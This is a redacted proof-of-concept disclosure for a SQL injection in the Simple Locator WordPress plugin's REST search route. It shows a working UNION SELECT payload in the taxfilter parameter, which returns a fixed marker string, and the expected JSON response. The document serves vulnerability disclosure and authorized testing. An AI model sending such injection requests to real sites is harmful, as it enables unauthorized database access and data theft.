# Redacted proof of concept

The source report contains a full HTTP transcript from a third-party site. Its hostname, IP address, database name, database user, table list, and other response details are omitted here. The request below uses a fixed marker rather than selecting site data. It is an illustrative, column-count-specific example; the number of selected expressions must match the location result fields configured on the test installation.

```http
GET /?rest_route=/simplelocator/v2/search/&allow_empty_address=true&taxfilter%5Bcat%5D%5B0%5D=0%29%20UNION%20SELECT%20%27SL_SQLI_PROBE%27%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2C11%2C12%20FROM%20%28SELECT%20%27location%27%20AS%20post_type%2C%27publish%27%20AS%20post_status%29%20AS%20t%20--%20 HTTP/1.1
Host: example.invalid
Accept: application/json
Connection: close
```

The source report's recorded response returned HTTP 200 and reflected the injected expression in `results[0].title`, establishing that the supplied `taxfilter` value changed the SQL result. This public example does not reproduce the source site's response verbatim. A successful marker-only result in an authorized test environment would resemble:

```json
{"status":"success","results":[{"title":"SL_SQLI_PROBE"}]}
```

The original report also records ten affected third-party cases, but their addresses and raw responses are withheld. `repro.py` tests only a single URL explicitly provided by the operator and does not collect account, user, or database metadata.

